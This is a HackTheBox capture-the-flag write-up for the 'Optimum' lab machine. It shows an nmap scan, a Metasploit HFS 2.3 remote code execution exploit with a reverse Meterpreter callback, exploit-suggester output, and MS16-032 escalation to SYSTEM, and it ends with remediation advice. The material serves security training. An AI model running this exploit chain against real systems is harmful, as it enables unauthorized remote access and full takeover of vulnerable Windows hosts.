# Optimum — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.149.169 | **Attacker IP:** 10.10.15.130

## Machine info

![Machine info](images/01-machine-card.png)

## Summary

**Optimum** is a HackTheBox machine built around a vulnerable HTTP File Server whose comment-parsing feature allows unauthenticated remote code execution, paired with an unpatched Secondary Logon service flaw that escalates the resulting foothold directly to SYSTEM.

**Attack chain:** HFS 2.3 Remote Code Execution → OPTIMUM\kostas → MS16-032 Secondary Logon Handle Privilege Escalation → SYSTEM

## 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -sV -sC -oN scan.txt 10.129.149.169

PORT   STATE SERVICE VERSION
80/tcp open  http    HttpFileServer httpd 2.3
|_http-server-header: HFS 2.3
|_http-title: HFS /
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

The scan found a single open port running HttpFileServer 2.3 by Rejetto, a version with a known unauthenticated remote code execution flaw, CVE-2014-7226.

## 2. Remote Code Execution via HFS 2.3

The rejetto_hfs_exec module was selected and configured against the target:

```
msf > use exploit/windows/http/rejetto_hfs_exec
msf exploit(windows/http/rejetto_hfs_exec) > set rhosts 10.129.149.169
msf exploit(windows/http/rejetto_hfs_exec) > set lhost 10.10.15.130
```

Launching the exploit returned a Meterpreter session:

![Meterpreter session opened via HFS 2.3](images/02-meterpreter-session.png)

The session confirmed access as a low-privileged local user:

```
meterpreter > getuid
Server username: OPTIMUM\kostas
```

## 3. Privilege Escalation via MS16-032

With the session backgrounded, `post/multi/recon/local_exploit_suggester` was run against it to identify local privilege escalation paths:

```
use local_exploit_suggester
set session 1
exploit
```

```
[*] 10.129.149.169 - Collecting local exploits for x86/windows...
[*] 10.129.149.169 - 268 exploit checks are being tried...
[+] 10.129.149.169 - exploit/windows/local/bypassuac_comhijack: The target appears to be vulnerable. Windows Server 2012 R2 appears vulnerable
[+] 10.129.149.169 - exploit/windows/local/bypassuac_eventvwr: The target appears to be vulnerable. Version Windows Server 2012 R2 appears vulnerable
[+] 10.129.149.169 - exploit/windows/local/bypassuac_sluihijack: The target appears to be vulnerable. Version Windows Server 2012 R2 appears vulnerable
[+] 10.129.149.169 - exploit/windows/local/cve_2020_0787_bits_arbitrary_file_move: The service is running, but could not be validated. Vulnerable Windows 8.1/Windows Server 2012 R2 build detected!
[+] 10.129.149.169 - exploit/windows/local/ms16_032_secondary_logon_handle_privesc: The service is running, but could not be validated. Windows session with multiple CPU cores detected
[+] 10.129.149.169 - exploit/windows/local/tokenmagic: The target appears to be vulnerable. Version Windows Server 2012 R2 appears vulnerable
[+] 10.129.149.169 - exploit/windows/persistence/bits: The target is vulnerable. Likely exploitable
[+] 10.129.149.169 - exploit/windows/persistence/powershell_profile: The target appears to be vulnerable. Powershell execution policy for CurrentUser (Undefined), will attempt to override
[+] 10.129.149.169 - exploit/windows/persistence/registry: The target is vulnerable. Registry writable
[+] 10.129.149.169 - exploit/windows/persistence/registry_active_setup: The target is vulnerable. Registry writable
[+] 10.129.149.169 - exploit/windows/persistence/registry_userinit: The target is vulnerable. Registry likely exploitable
[+] 10.129.149.169 - exploit/windows/persistence/service_for_user/lock_unlock: The target appears to be vulnerable. Target is likely exploitable
[+] 10.129.149.169 - exploit/windows/persistence/service_for_user/logon: The target appears to be vulnerable. Target is likely exploitable
[+] 10.129.149.169 - exploit/windows/persistence/service_for_user/schedule: The target appears to be vulnerable. Target is likely exploitable
[+] 10.129.149.169 - exploit/windows/persistence/startup_folder: The target appears to be vulnerable. Likely exploitable
[+] 10.129.149.169 - exploit/windows/persistence/userinit_mpr_logon_script: The target is vulnerable. Registry path is writable
```

Of the flagged modules, ms16_032_secondary_logon_handle_privesc was selected and configured:

```
msf > use exploit/windows/local/ms16_032_secondary_logon_handle_privesc
msf exploit(windows/local/ms16_032_secondary_logon_handle_privesc) > set session 1
msf exploit(windows/local/ms16_032_secondary_logon_handle_privesc) > set lhost 10.10.15.130
```

Running the exploit opened a new Meterpreter session with elevated privileges:

```
msf exploit(windows/local/ms16_032_secondary_logon_handle_privesc) > exploit

[*] Meterpreter session 2 opened (10.10.15.130:4444 -> 10.129.149.169:49175)
```

SYSTEM privileges were confirmed directly:

```
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

A native shell was opened from the session:

```
meterpreter > shell
Process 2084 created.
Channel 1 created.
Microsoft Windows [Version 6.3.9600]
(c) 2013 Microsoft Corporation. All rights reserved.
C:\Users\kostas\Desktop>
```

Both target files were present directly on the desktops of kostas and Administrator.

![User target file](images/03-user-flag.png)

![System target file](images/04-system-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| HFS 2.3's comment-parsing feature was vulnerable to unauthenticated remote code execution via CVE-2014-7226 | Upgrade HttpFileServer to a patched version or replace it with a maintained file-sharing solution |
| The Secondary Logon service was vulnerable to MS16-032, a local token-handling flaw letting any local user escalate to SYSTEM | Apply the MS16-032 security update and keep the OS on a current patch level |
